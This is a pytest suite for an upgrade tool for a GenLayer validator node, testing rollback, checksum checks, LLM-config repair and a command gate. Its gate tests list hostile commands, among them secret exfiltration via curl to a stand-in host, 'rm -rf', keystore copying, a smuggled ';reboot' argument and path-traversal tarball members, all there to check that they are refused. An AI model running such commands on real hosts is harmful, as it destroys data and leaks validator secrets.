"""glv-upgrade tests. Fully offline: a real install tree in a temp folder, a real release
tarball built per test, fake systemctl/journalctl/curl/docker/systemd-run on PATH, and a
simulated node and chain behind the host's http(). conftest.py refuses non-loopback sockets."""
import builtins
import io
import json
import os

import pytest

import glv_upgrade as gu
from simtree import (INCIDENT_LLM, KEY_SECRET, NEW, NEW_GENVM, OLD, RELEASE_LLM, SECRET, VALIDATOR,
                     Sim, SimHost)


def run(sim, argv, host=None):
    host = host or SimHost(sim)
    out = io.StringIO()
    rc = gu.main(argv, host=host, out=out)
    return rc, out.getvalue(), host


def state(sim):
    with open(os.path.join(sim.state_dir, "state.json")) as fh:
        return json.load(fh)


def everything_written(sim, text=""):
    parts = [text]
    for root, dirs, files in os.walk(sim.state_dir):
        for f in files:
            parts.append(open(os.path.join(root, f), errors="replace").read())
    return "\n".join(parts)


@pytest.fixture
def sim(tmp_path, monkeypatch):
    return Sim(tmp_path, monkeypatch)


LIVE = ("--yes", "--no-window", "--llm-fix", "release")


# ---------------------------------------------------------------- dry run
def test_dry_run_changes_nothing_and_prints_exact_commands(sim):
    sim.serve()
    before = sim.snapshot()
    rc, out, h = run(sim, sim.args("--dry-run", "--offline"))
    assert rc == 0
    assert sim.snapshot() == before, "the dry run changed a file"
    assert not os.path.exists(sim.state_dir), "the dry run wrote state"
    calls = "\n".join(sim.calls())
    for bad in ("systemctl stop", "systemctl start", "systemd-run", "curl "):
        assert bad not in calls
    for exact in ("$ curl -fL --retry 3 --proto =https -o %s/genlayer-node-linux-amd64-v0.6.2.tar.gz" % sim.install,
                  "$ tar -xzf %s/genlayer-node-linux-amd64-v0.6.2.tar.gz -C %s --strip-components=1" % (sim.install, sim.new),
                  "$ systemctl stop genlayer-node", "$ systemctl start genlayer-node",
                  "/bin/setup.py' --precompile false", "doctor precompile --genvm-root",
                  "%s/v0.6.1/data -> %s/data" % (sim.install, sim.new)):
        assert exact in out, exact
    assert "DRY RUN: nothing was changed" in out


def test_dry_run_with_local_tarball_previews_the_llm_incident(sim):
    tgz, sums = sim.local()
    before = sim.snapshot()
    rc, out, _ = run(sim, sim.args("--dry-run", "--offline", "--tarball", tgz))
    assert rc == 0 and sim.snapshot() == before
    assert "[PASS] Checksum" in out
    assert "GenVM %s" % NEW_GENVM in out
    assert "opt/genvm/%s/bin/setup.py" % NEW_GENVM in out        # real name, no placeholder
    assert "<genvm-version>" not in out
    assert "[WARN] LLM config (new release): as shipped it reads" in out
    assert "OPENAIKEY" in out and "OPENROUTERKEY (openrouter)" in out
    assert "--llm-fix release" in out


def test_dry_run_step_list_is_the_list_the_live_run_executes(sim):
    tgz, _ = sim.local()
    rc, dry, _ = run(sim, sim.args("--dry-run", "--offline", "--tarball", tgz, *LIVE))
    rc2, live, _ = run(sim, sim.args("--tarball", tgz, *LIVE))
    assert rc == 0 and rc2 == 0
    import re
    planned = re.findall(r"^\s+\d+\. ([^\n]+)", dry, re.M)
    done = re.findall(r"^\[\d+/\d+\] ([^\n]+)", live, re.M)
    assert [p.split(". ")[0] for p in planned] == done


# ---------------------------------------------------------------- happy path
def test_upgrade_happy_path(sim):
    sim.serve()
    rc, out, h = run(sim, sim.args(*LIVE))
    assert rc == 0, out
    assert os.path.realpath(sim.current) == sim.new
    assert sim.node_state() == "active"
    assert open(os.path.join(sim.install, "VERSION")).read().strip() == NEW
    # data (with the keystore) moved, old release otherwise untouched
    assert os.path.isfile(os.path.join(sim.new, "data/node/keystore/UTC--2026-12-01--operator"))
    assert not os.path.exists(os.path.join(sim.old, "data"))
    assert os.path.isfile(os.path.join(sim.old, "bin/genlayernode"))
    # config carried over, root_dir pointed at the packaged GenVM, example kept
    cfg = open(os.path.join(sim.new, "configs/node/config.yaml")).read()
    assert VALIDATOR in cfg and "root_dir: ./opt/genvm/current" in cfg
    assert os.path.isfile(os.path.join(sim.new, "configs/node/config.yaml.release-example"))
    assert os.path.isfile(os.path.join(sim.new, "configs/node/protocol-manifest.json"))
    assert "node.newfeature.enabled" in out
    # GenVM setup ran from the real folder, then precompile
    g = os.path.join(sim.new, "opt/genvm", NEW_GENVM)
    assert open(os.path.join(g, ".setup-done")).read().startswith("--precompile false")
    assert os.path.exists(os.path.join(g, ".precompiled"))
    # the incident fix applied in the staged release, shipped file backed up
    act = os.path.join(g, "config", gu.LLM_ACTIVE)
    assert open(act).read() == RELEASE_LLM
    assert open(act + ".orig-backup").read() == INCIDENT_LLM
    # dead-man armed before the stop, disarmed at the end; stop before start
    calls = sim.calls()
    i_arm = next(i for i, c in enumerate(calls) if c.startswith("systemd-run"))
    i_stop = calls.index("systemctl stop genlayer-node")
    i_start = calls.index("systemctl start genlayer-node")
    assert i_arm < i_stop < i_start
    assert any(c.startswith("systemctl stop glv-upgrade-deadman-") and c.endswith(".timer") for c in calls)
    st = state(sim)
    assert st["phase"] == "done" and st["from_version"] == OLD and st["to_version"] == NEW
    assert "UPGRADED v0.6.1 -> v0.6.2" in out


def test_backup_has_hashes_keystore_metadata_and_no_secrets(sim):
    sim.serve()
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 0
    d = state(sim)["backup_dir"]
    man = json.load(open(os.path.join(d, "manifest.json")))
    names = {f["name"] for f in man["files"]}
    assert {"config.yaml", "protocol-manifest.json", "old-genvm-module-llm.yaml",
            "old-genvm-modules-llm-release.yaml", "genlayer-node.service"} <= names
    for f in man["files"]:
        assert len(f["sha256"]) == 64
        assert oct(os.stat(os.path.join(d, f["name"])).st_mode)[-3:] == "600"
    ks = man["keystore_metadata"]
    assert ks[0]["name"] == "UTC--2026-12-01--operator" and ks[0]["size"] == len(KEY_SECRET)
    assert "OPENROUTERKEY" in man["env_key_names"]
    assert not any("keystore" in n.lower() for n in os.listdir(d))
    blob = everything_written(sim, out)
    assert SECRET not in blob
    assert "KEYSTORE-CONTENT-MUST-NEVER-APPEAR" not in blob


def test_secret_files_are_never_opened_by_python(sim, monkeypatch):
    sim.serve()
    real_open = builtins.open

    def guarded(path, *a, **k):
        p = str(path)
        if p.endswith("node.env") or "/keystore/" in p:
            raise AssertionError("glv-upgrade opened a secret file: %s" % p)
        return real_open(path, *a, **k)
    monkeypatch.setattr(builtins, "open", guarded)
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 0, out
    monkeypatch.setattr(builtins, "open", real_open)
    rc, out, _ = run(sim, sim.cmd("rollback", "--yes"))
    assert rc == 0


# ---------------------------------------------------------------- rollback
def test_one_command_rollback_after_success(sim):
    sim.serve()
    assert run(sim, sim.args(*LIVE))[0] == 0
    rc, out, _ = run(sim, sim.cmd("rollback", "--yes"))
    assert rc == 0, out
    assert os.path.realpath(sim.current) == sim.old
    assert os.path.isfile(os.path.join(sim.old, "data/node/keystore/UTC--2026-12-01--operator"))
    assert not os.path.exists(os.path.join(sim.new, "data"))
    assert sim.node_state() == "active"
    assert open(os.path.join(sim.install, "VERSION")).read().strip() == OLD
    assert state(sim)["phase"] == "rolled_back"
    assert "data folder has been used by v0.6.2" in out
    # a second rollback has nothing to do
    rc, out, _ = run(sim, sim.cmd("rollback", "--yes"))
    assert rc == 1 and "Nothing to roll back" in out


def test_rollback_dry_run_and_prompt(sim):
    sim.serve()
    assert run(sim, sim.args(*LIVE))[0] == 0
    before = sim.snapshot()
    rc, out, _ = run(sim, sim.cmd("rollback", "--dry-run"))
    assert rc == 0 and "DRY RUN" in out and os.path.realpath(sim.current) == sim.new
    h = SimHost(sim, answers=["nope"])
    h.tty = True
    rc, out, _ = run(sim, sim.cmd("rollback"), host=h)
    assert rc == 1 and os.path.realpath(sim.current) == sim.new
    assert {k: v for k, v in sim.snapshot().items() if "/var/lib/" not in k} == \
        {k: v for k, v in before.items() if "/var/lib/" not in k}
    h = SimHost(sim, answers=[OLD])
    h.tty = True
    rc, out, _ = run(sim, sim.cmd("rollback"), host=h)
    assert rc == 0 and os.path.realpath(sim.current) == sim.old


def test_unhealthy_new_release_rolls_back_automatically(sim):
    sim.serve(broken=["BROKEN_HEALTH"])
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == gu.EXIT_ROLLED_BACK, out
    assert "verification failed" in out and "ROLLED BACK to v0.6.1" in out
    assert os.path.realpath(sim.current) == sim.old
    assert os.path.isdir(os.path.join(sim.old, "data/node/keystore"))
    assert sim.node_state() == "active"
    assert os.path.isdir(sim.new), "the failed release is kept for diagnosis"
    assert state(sim)["phase"] == "rolled_back"


def test_service_that_fails_to_start_rolls_back(sim):
    sim.serve(broken=["BROKEN_START"])
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == gu.EXIT_ROLLED_BACK
    assert "failed to start" in out
    assert os.path.realpath(sim.current) == sim.old and sim.node_state() == "active"


def test_no_auto_rollback_leaves_new_release_and_rollback_works_later(sim):
    sim.serve(broken=["BROKEN_HEALTH"])
    rc, out, _ = run(sim, sim.args(*LIVE, "--no-auto-rollback"))
    assert rc == gu.EXIT_ROLLED_BACK and os.path.realpath(sim.current) == sim.new
    assert state(sim)["phase"] == "verify_failed"
    rc, out, _ = run(sim, sim.cmd("status"))
    assert "ATTENTION" in out
    # the next upgrade attempt is refused until this is settled
    rc, out, _ = run(sim, sim.cmd("rollback", "--yes"))
    assert rc == 0 and os.path.realpath(sim.current) == sim.old


def test_deadman_rolls_back_a_run_that_died_mid_switch(sim, monkeypatch):
    sim.serve()

    def die(self, f):
        raise SystemExit("process killed")          # not caught by the run: simulates a dead process
    with monkeypatch.context() as m:
        m.setattr(gu.Upgrader, "s_verify_new", die)
        with pytest.raises(SystemExit):
            run(sim, sim.args(*LIVE))
    st = state(sim)
    assert st["phase"] == "switching" and os.path.realpath(sim.current) == sim.new
    # what the dead-man timer runs: wrong run id is a no-op, the right one rolls back
    rc, out, _ = run(sim, sim.cmd("rollback", "--if-unfinished", "20000101T000000Z"))
    assert rc == 0 and os.path.realpath(sim.current) == sim.new
    # an upgrade is refused while the dead run is unsettled
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "stopped in phase 'switching'" in out
    rc, out, _ = run(sim, sim.cmd("rollback", "--if-unfinished", st["run_id"]))
    assert rc == gu.EXIT_ROLLED_BACK, out
    assert os.path.realpath(sim.current) == sim.old
    assert os.path.isdir(os.path.join(sim.old, "data/node/keystore"))
    assert "dead-man" in out


def test_deadman_is_a_noop_after_success(sim):
    sim.serve()
    assert run(sim, sim.args(*LIVE))[0] == 0
    rc, out, _ = run(sim, sim.cmd("rollback", "--if-unfinished", state(sim)["run_id"]))
    assert rc == 0 and out == "" and os.path.realpath(sim.current) == sim.new


def test_interrupt_during_switch_rolls_back(sim, monkeypatch):
    sim.serve()

    def ctrl_c(self, f):
        raise gu.Interrupted()
    monkeypatch.setattr(gu.Upgrader, "s_version_file", ctrl_c)
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == gu.EXIT_ROLLED_BACK and "interrupted" in out
    assert os.path.realpath(sim.current) == sim.old and sim.node_state() == "active"


# ---------------------------------------------------------------- the LLM incident
def test_llm_mismatch_without_a_choice_stops_before_the_node_is_touched(sim):
    sim.serve()
    rc, out, _ = run(sim, sim.args("--yes", "--no-window"))
    assert rc == 1
    assert "no usable LLM backend" in out and "--llm-fix release" in out
    assert os.path.realpath(sim.current) == sim.old
    assert "systemctl stop genlayer-node" not in sim.calls()
    assert sim.node_state() == "active"
    # the staged folder is reused: no second download or extraction
    n_tar = len([c for c in sim.calls() if c.startswith("curl")])
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 0, out
    assert "staged by an earlier glv-upgrade run" in out
    assert len([c for c in sim.calls() if c.startswith("curl")]) == n_tar


def test_llm_fix_asked_interactively(sim):
    sim.serve()
    h = SimHost(sim, answers=["", NEW])     # Enter = recommended fix; then confirm the switch
    h.tty = True
    rc, out, _ = run(sim, sim.args("--no-window"), host=h)
    assert rc == 0, out
    assert "release (recommended)" in out
    g = os.path.join(sim.new, "opt/genvm", NEW_GENVM, "config", gu.LLM_ACTIVE)
    assert open(g).read() == RELEASE_LLM


def test_llm_fix_none_is_caught_by_the_journal_and_rolled_back(sim):
    """If the operator insists on no fix, the node starts, GenVM logs 'no valid backend
    detected' and verification fails: the incident would have been silent otherwise."""
    sim.serve()
    rc, out, _ = run(sim, sim.args("--yes", "--no-window", "--llm-fix", "none"))
    assert rc == gu.EXIT_ROLLED_BACK, out
    assert "no valid backend detected" in out
    assert os.path.realpath(sim.current) == sim.old


def test_llm_fix_carry_uses_old_config(tmp_path, monkeypatch):
    sim = Sim(tmp_path, monkeypatch)
    sim.serve(release_llm=None)          # new release ships no release config
    rc, out, _ = run(sim, sim.args("--yes", "--no-window", "--llm-fix", "carry"))
    assert rc == 0, out
    g = os.path.join(sim.new, "opt/genvm", NEW_GENVM, "config", gu.LLM_ACTIVE)
    assert open(g).read() == RELEASE_LLM          # the old release's active (fixed) config
    rc, out, _ = run(sim, sim.cmd("rollback", "--yes"))
    assert rc == 0


def test_llm_fix_release_impossible_when_release_config_missing(tmp_path, monkeypatch):
    sim = Sim(tmp_path, monkeypatch)
    sim.serve(release_llm=None)
    rc, out, _ = run(sim, sim.args("--yes", "--no-window", "--llm-fix", "release"))
    assert rc == 1 and "not possible here" in out
    assert os.path.realpath(sim.current) == sim.old


def test_llm_ok_release_needs_no_fix(sim):
    sim.serve(active_llm=RELEASE_LLM)
    rc, out, _ = run(sim, sim.args("--yes", "--no-window"))    # --llm-fix ask, but nothing to ask
    assert rc == 0, out
    g = os.path.join(sim.new, "opt/genvm", NEW_GENVM, "config", gu.LLM_ACTIVE)
    assert not os.path.exists(g + ".orig-backup")


def test_literal_key_in_llm_config_is_never_copied_or_backed_up(tmp_path, monkeypatch):
    lit = RELEASE_LLM.replace("${ENV[OPENROUTERKEY]}", "sk-literal-" + "x" * 20)
    sim = Sim(tmp_path, monkeypatch, old_active=lit)
    sim.serve()
    rc, out, _ = run(sim, sim.args("--yes", "--no-window", "--llm-fix", "release"))
    assert rc == 0, out
    man = json.load(open(os.path.join(state(sim)["backup_dir"], "manifest.json")))
    assert "old-genvm-module-llm.yaml" not in {f["name"] for f in man["files"]}
    assert any("literal API key" in s["why"] for s in man["skipped"])
    assert "sk-literal-" not in everything_written(sim, out)


def test_check_llm_command_on_the_incident_tree(tmp_path, monkeypatch):
    sim = Sim(tmp_path, monkeypatch, old_active=INCIDENT_LLM)
    rc, out, _ = run(sim, sim.cmd("check-llm"))
    assert rc == 1
    assert "MISMATCH" in out and "cp -p genvm-modules-llm-release.yaml genvm-module-llm.yaml" in out
    assert SECRET not in out
    sim2 = Sim(tmp_path / "b", monkeypatch)
    rc, out, _ = run(sim2, sim2.cmd("check-llm"))
    assert rc == 0 and "OK" in out


# ---------------------------------------------------------------- verification of the release
def test_checksum_mismatch_refuses_and_touches_nothing(sim):
    tgz, sums = sim.serve()
    with open(tgz, "ab") as fh:
        fh.write(b"tampered")
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "MISMATCH" in out
    assert not os.path.exists(sim.new)
    assert os.path.realpath(sim.current) == sim.old
    assert "systemctl stop genlayer-node" not in sim.calls()


def test_unlisted_tarball_and_missing_sums_are_refused(sim):
    tgz, sums = sim.local()
    open(sums, "w").write("%s  some-other-file.tar.gz\n" % ("0" * 64))
    rc, out, _ = run(sim, sim.args(*LIVE, "--tarball", tgz))
    assert rc == 1 and "no line for" in out
    os.remove(sums)
    rc, out, _ = run(sim, sim.args(*LIVE, "--tarball", tgz))
    assert rc == 1 and "no genlayer-node_v0.6.2_SHA256SUMS" in out
    rc, out, _ = run(sim, sim.args(*LIVE, "--tarball", tgz, "--allow-unverified"))
    assert rc == 0 and "UNVERIFIED" in out


@pytest.mark.parametrize("evil,why", [
    ([("file", "genlayer-node-v0.6.2/../../etc/cron.d/x", None)], "climbs out"),
    ([("file", "/etc/passwd-x", None)], "absolute"),
    ([("sym", "genlayer-node-v0.6.2/bin/escape", "/etc")], "symlink points outside"),
    ([("sym", "genlayer-node-v0.6.2/bin/up", "../../../etc")], "symlink points outside"),
])
def test_unsafe_tarball_members_are_refused(sim, evil, why):
    tgz, _ = sim.local(evil=evil)
    rc, out, _ = run(sim, sim.args(*LIVE, "--tarball", tgz))
    assert rc == 1 and why in out
    assert not os.path.exists(sim.new)


def test_tarball_with_a_data_folder_is_refused(sim):
    tgz, _ = sim.local(extra={"data/node/keystore/planted": "x"})
    rc, out, _ = run(sim, sim.args(*LIVE, "--tarball", tgz))
    assert rc == 1 and "data/ folder" in out


def test_root_dir_without_current_link_points_at_versioned_genvm(sim):
    sim.serve(current_link=False, active_llm=RELEASE_LLM)
    rc, out, _ = run(sim, sim.args(*LIVE, "--no-precompile"))
    assert rc == 0, out
    cfg = open(os.path.join(sim.new, "configs/node/config.yaml")).read()
    assert "root_dir: ./opt/genvm/%s" % NEW_GENVM in cfg
    assert "doctor precompile" not in "\n".join(sim.calls())


# ---------------------------------------------------------------- pre-flight refusals
def test_unit_running_a_versioned_folder_is_refused(sim):
    sim.serve()
    text = open(sim.unit_file).read().replace(sim.current, sim.old)
    open(sim.unit_file, "w").write(text)
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "Switching the symlink would not change what systemd runs" in out
    assert not os.path.exists(sim.new)


def test_current_as_real_folder_is_refused(tmp_path, monkeypatch):
    sim = Sim(tmp_path, monkeypatch)
    os.unlink(sim.current)
    os.rename(sim.old, sim.current)
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "is not a symlink" in out


def test_same_and_older_versions_are_refused(sim):
    rc, out, _ = run(sim, sim.args(*LIVE, version=OLD))
    assert rc == 1 and "already running" in out
    rc, out, _ = run(sim, sim.args(*LIVE, version="v0.5.14"))
    assert rc == 1 and "older than" in out
    rc, out, _ = run(sim, sim.args(*LIVE, version="latest"))
    assert rc == 1 and "not a release name" in out


def test_fresh_data_mode_refused_when_keystore_lives_in_data(sim):
    sim.serve()
    rc, out, _ = run(sim, sim.args(*LIVE, "--data", "fresh"))
    assert rc == 1 and "could not sign" in out


def test_failover_standby_is_refused(sim):
    sim.serve()
    open(os.path.join(sim.fake, "unitfilestate"), "w").write("masked\n")
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "standby" in out


def test_foreign_release_folder_is_not_overwritten(sim):
    sim.serve()
    os.makedirs(sim.new)
    open(os.path.join(sim.new, "mine.txt"), "w").write("operator's own files")
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "not staged by glv-upgrade" in out
    assert open(os.path.join(sim.new, "mine.txt")).read() == "operator's own files"


def test_restage_renames_aside_never_deletes(sim):
    sim.serve()
    assert run(sim, sim.args("--yes", "--no-window"))[0] == 1      # stops at the LLM question, staged
    rc, out, _ = run(sim, sim.args(*LIVE, "--restage"))
    assert rc == 0, out
    aside = [d for d in os.listdir(sim.install) if d.startswith(NEW + ".glv-aside-")]
    assert len(aside) == 1


def test_copy_mode_keeps_old_data(sim):
    sim.serve()
    rc, out, _ = run(sim, sim.args(*LIVE, "--data", "copy"))
    assert rc == 0, out
    for d in (sim.old, sim.new):
        assert os.path.isfile(os.path.join(d, "data/node/keystore/UTC--2026-12-01--operator"))
    rc, out, _ = run(sim, sim.cmd("rollback", "--yes"))
    assert rc == 0 and os.path.realpath(sim.current) == sim.old
    assert os.path.isdir(os.path.join(sim.new, "data")), "copy mode leaves the new copy alone"


def test_not_root_is_refused_live_but_dry_run_works(sim):
    sim.serve()
    h = SimHost(sim)
    h.root = False
    rc, out, _ = run(sim, sim.args(*LIVE), host=h)
    assert rc == 1 and "Run with sudo" in out
    h = SimHost(sim)
    h.root = False
    rc, out, _ = run(sim, sim.args("--dry-run", "--offline"), host=h)
    assert rc == 0


def test_confirmation_prompt_wrong_answer_stops_before_the_stop(sim):
    sim.serve()
    h = SimHost(sim, answers=["yes"])
    h.tty = True
    rc, out, _ = run(sim, sim.args("--no-window", "--llm-fix", "release"), host=h)
    assert rc == 1 and "not confirmed" in out
    assert "systemctl stop genlayer-node" not in sim.calls() and sim.node_state() == "active"
    rc, out, _ = run(sim, sim.args("--no-window", "--llm-fix", "release"))   # no tty, no --yes
    assert rc == 1 and "pass --yes" in out


def test_lock_prevents_two_runs(sim):
    import fcntl
    sim.serve()
    os.makedirs(sim.state_dir, exist_ok=True)
    fh = open(os.path.join(sim.state_dir, "lock"), "w")
    fcntl.flock(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == 1 and "another glv-upgrade run" in out
    fh.close()


# ---------------------------------------------------------------- maintenance window
def _word(n):
    return "%064x" % n


def chain(host, now, started_ago, min_dur, selectable=True, epoch=7):
    sel = gu.chaos.selector
    start = int(now - started_ago)
    addrs = [VALIDATOR if selectable else "0x" + "11" * 20]
    host.chain = {
        sel("epoch()"): "0x" + _word(epoch),
        sel("epochMinDuration()"): "0x" + _word(min_dur),
        sel("epochZeroMinDuration()"): "0x" + _word(min_dur),
        sel("epochOdd()" if epoch % 2 else "epochEven()"): "0x" + _word(start) + _word(0) + _word(0),
        sel("selectableValidators()"): "0x" + _word(32) + _word(len(addrs)) + "".join(
            "%064x" % int(a, 16) for a in addrs),
    }


def counter(fn):
    return lambda t: "genlayer_node_genvm_executions_total %d\n" % fn(t)


IDLE = counter(lambda t: 9)
ALWAYS_BUSY = counter(lambda t: t)


def test_window_waits_while_busy_then_switches_when_quiet(sim):
    sim.serve()
    h = SimHost(sim)
    chain(h, h.t, started_ago=3600, min_dur=86400)
    t0 = h.t
    h.metric_fn = counter(lambda t: min(t - t0, 120))     # busy for two minutes, then quiet
    rc, out, _ = run(sim, sim.args("--yes", "--llm-fix", "release"), host=h)
    assert rc == 0, out
    assert "[WAIT] the node is working on a round: 5 GenVM execution(s) in 5 s" in out
    assert "waiting 10 s" in out
    assert "[OK]   no GenVM executions and no consensus submissions" in out
    assert "validator IS in the selectable set" in out


def test_window_never_quiet_aborts_before_downtime(sim):
    sim.serve()
    h = SimHost(sim)
    chain(h, h.t, started_ago=3600, min_dur=86400)
    h.metric_fn = ALWAYS_BUSY
    rc, out, _ = run(sim, sim.args("--yes", "--llm-fix", "release", "--max-wait", "60"), host=h)
    assert rc == 1 and "no quiet moment within 1 min" in out
    assert "systemctl stop genlayer-node" not in sim.calls() and os.path.realpath(sim.current) == sim.old
    assert state(sim)["phase"] == "aborted"


def test_window_epoch_just_started_waits(sim):
    sim.serve()
    h = SimHost(sim)
    chain(h, h.t, started_ago=60, min_dur=86400)
    h.metric_fn = IDLE
    rc, out, _ = run(sim, sim.args("--yes", "--llm-fix", "release", "--max-wait", "600"), host=h)
    assert "[WAIT] epoch 7 started 1 min ago" in out
    assert rc == 0, out        # the fake clock moves on until the margin has passed


def test_window_next_epoch_too_close_waits(sim):
    sim.serve()
    h = SimHost(sim)
    chain(h, h.t, started_ago=3600, min_dur=3600 + 300)    # next epoch can begin in 5 min
    h.metric_fn = IDLE
    rc, out, _ = run(sim, sim.args("--yes", "--llm-fix", "release", "--max-wait", "60"), host=h)
    import re
    assert rc == 1 and re.search(r"\[WAIT\] the next epoch can begin in [45] min; need 16 min of room", out), out


def test_window_not_selectable_switches_even_if_busy(sim):
    sim.serve()
    h = SimHost(sim)
    chain(h, h.t, started_ago=3600, min_dur=86400, selectable=False)
    h.metric_fn = ALWAYS_BUSY
    rc, out, _ = run(sim, sim.args("--yes", "--llm-fix", "release"), host=h)
    assert rc == 0 and "not selectable this epoch" in out


def test_window_with_chain_unreachable_decides_on_activity(sim):
    sim.serve()
    h = SimHost(sim)
    h.metric_fn = IDLE
    rc, out, _ = run(sim, sim.args("--yes", "--llm-fix", "release"), host=h)
    assert rc == 0 and "epoch not read" in out


# ---------------------------------------------------------------- the gate
HOSTILE = [
    ["rm", "-rf", "/opt/genlayer"],
    ["bash", "-c", "systemctl stop genlayer-node"],
    ["systemctl", "restart", "genlayer-node"],
    ["systemctl", "stop", "docker"],
    ["systemctl", "disable", "genlayer-node"],
    ["systemctl", "stop", "evil.timer"],
    ["cat", "/opt/genlayer/node.env"],
    ["cp", "-a", "/opt/genlayer/node.env", "/opt/genlayer/x"],
    ["cp", "-a", "/opt/genlayer/v0.6.1/data", "/tmp/exfil"],
    ["cp", "-a", "/opt/genlayer/v0.6.1/data/node/keystore", "/opt/genlayer/k"],
    ["curl", "-fL", "--retry", "3", "--proto", "=https", "-o", "/etc/cron.d/x", "https://e.invalid/x"],
    ["curl", "-fL", "--retry", "3", "--proto", "=https", "-o", "/opt/genlayer/x", "http://e.invalid/x"],
    ["curl", "-d", "@/opt/genlayer/node.env", "https://e.invalid"],
    ["tar", "-xzf", "/opt/genlayer/x.tar.gz", "-C", "/", "--strip-components=1"],
    ["tar", "-xzf", "/opt/genlayer/x.tar.gz", "-C", "/opt/genlayer/../../etc", "--strip-components=1"],
    ["python3", "-c", "print(1)"],
    ["python3", "/tmp/setup.py"],
    ["/opt/genlayer/v0.6.2/bin/genlayernode", "account", "export"],
    ["systemd-run", "--unit", "x", "/bin/sh"],
    ["systemctl", "stop", "genlayer-node;reboot"],
    ["cosign", "sign-blob", "/opt/genlayer/x"],
    ["/tmp/evil/systemctl", "stop", "genlayer-node"],
]


@pytest.mark.parametrize("argv", HOSTILE, ids=[" ".join(a)[:40] for a in HOSTILE])
def test_gate_refuses_hostile_commands(argv):
    h = gu.Host("/opt/genlayer/node.env", "/opt/genlayer", "/var/lib/glv-upgrade")
    h.expected_bins = {"/opt/genlayer/v0.6.2/bin/genlayernode"}
    with pytest.raises(gu.Refused):
        gu.gate(h, argv)


def test_gate_allows_exactly_the_planned_commands(sim):
    tgz, _ = sim.local()
    h = SimHost(sim)
    out = io.StringIO()
    a = gu.parse_args(sim.args("--dry-run", "--offline", "--tarball", tgz, "--data", "copy"))
    u = gu.Upgrader(a, h, out)
    u.new_run()
    f = u.preflight()
    n = 0
    for s in u.plan(f):
        if s.argv:
            assert gu.gate(h, s.argv)
            n += 1
    assert n >= 6


def test_file_operations_stay_inside_install_and_state(sim):
    h = SimHost(sim)
    with pytest.raises(gu.Refused):
        h.rename(sim.old, "/tmp/elsewhere")
    with pytest.raises(gu.Refused):
        h.swap_symlink("/etc/alternatives/x", sim.old)
    with pytest.raises(gu.Refused):
        h.copy_file(sim.env_file, os.path.join(sim.install, "copy"))
    with pytest.raises(gu.Refused):
        h.swap_symlink(sim.old, sim.new)        # a real folder is never replaced


# ---------------------------------------------------------------- small parts
def test_version_order():
    keys = ["v0.5.14", "v0.6.0", "v0.6.1-alpha.1", "v0.6.1-rc.1", "v0.6.1-rc.2", "v0.6.1", "v0.6.10"]
    assert sorted(keys, key=gu.ver_key) == keys
    assert gu.ver_key("latest") is None and gu.ver_key("0.6.1") is None


def test_sums_entry_matches_exact_name_only():
    text = "%s  genlayer-node-linux-amd64-v0.6.2.tar.gz\n%s  genlayer-node-linux-amd64-v0.6.2.tar.gz.bak\n" % ("a" * 64, "b" * 64)
    assert gu.sums_entry(text, "genlayer-node-linux-amd64-v0.6.2.tar.gz") == "a" * 64
    assert gu.sums_entry(text, "genlayer-node-linux-amd64-v0.6.3.tar.gz") is None


def test_set_root_dir_needs_exactly_one_line():
    assert "root_dir: ./opt/genvm/current" in gu.set_root_dir("genvm:\n  root_dir: ./opt/genvm/x\n", "./opt/genvm/current")
    with pytest.raises(gu.Abort):
        gu.set_root_dir("genvm:\n  root_dir: a\nother:\n  root_dir: b\n", "./x")


def test_data_root():
    assert gu.data_root("/opt/genlayer/v1", "./data/node") == "/opt/genlayer/v1/data"
    assert gu.data_root("/opt/genlayer/v1", "/srv/gl/data") is None


def test_status_command(sim):
    sim.serve()
    rc, out, _ = run(sim, sim.cmd("status"))
    assert rc == 0 and "no glv-upgrade run on record" in out
    run(sim, sim.args(*LIVE))
    rc, out, _ = run(sim, sim.cmd("status"))
    assert "phase: done" in out and "rollback available" in out and "v0.6.1, v0.6.2" in out


def test_kit_layout_facts_still_hold():
    """The layout glv-upgrade assumes, checked against the kit's own files and the captured
    node install.sh (v0.6.1, hash-checked by ReleaseAttest)."""
    kit = os.path.join(os.path.dirname(__file__), "..", "..", "..")
    inst = open(os.path.join(kit, "install.sh")).read()
    assert 'ln -sfn "/opt/genlayer/${ver}" /opt/genlayer/current' in inst
    assert "--strip-components=1" in inst
    unit = open(os.path.join(kit, "systemd", "genlayer-node.service")).read()
    assert "WorkingDirectory=/opt/genlayer/current" in unit
    assert "datadir: ./data/node" in open(os.path.join(kit, "config", "config.clarke.yaml")).read()
    node = open(os.path.join(kit, "contracts", "release-attest", "tests", "fixtures",
                             "gcs_node_v0.6.1_install.sh")).read()
    assert 'python3 "$GENVM_DIR/bin/setup.py" --precompile false' in node
    assert "doctor precompile --genvm-root" in node
    assert gu.COSIGN_IDENTITY.replace("\\", "") in node.replace("\\", "")
    assert 'genlayer-node_${version}_SHA256SUMS' in node


def test_failure_before_the_stop_does_not_restart_the_node(sim, monkeypatch):
    sim.serve()

    def arm_fails(self, argv, cwd=None, timeout=1800):
        if argv[0] == "systemd-run":
            return 1, "Failed to start transient timer unit"
        return gu.Host.change(self, argv, cwd, timeout)
    monkeypatch.setattr(SimHost, "change", arm_fails)
    rc, out, _ = run(sim, sim.args(*LIVE))
    assert rc == gu.EXIT_ROLLED_BACK and "nothing to undo" in out
    assert "systemctl stop genlayer-node" not in sim.calls()
    assert "systemctl start genlayer-node" not in sim.calls()
    assert os.path.realpath(sim.current) == sim.old and sim.node_state() == "active"
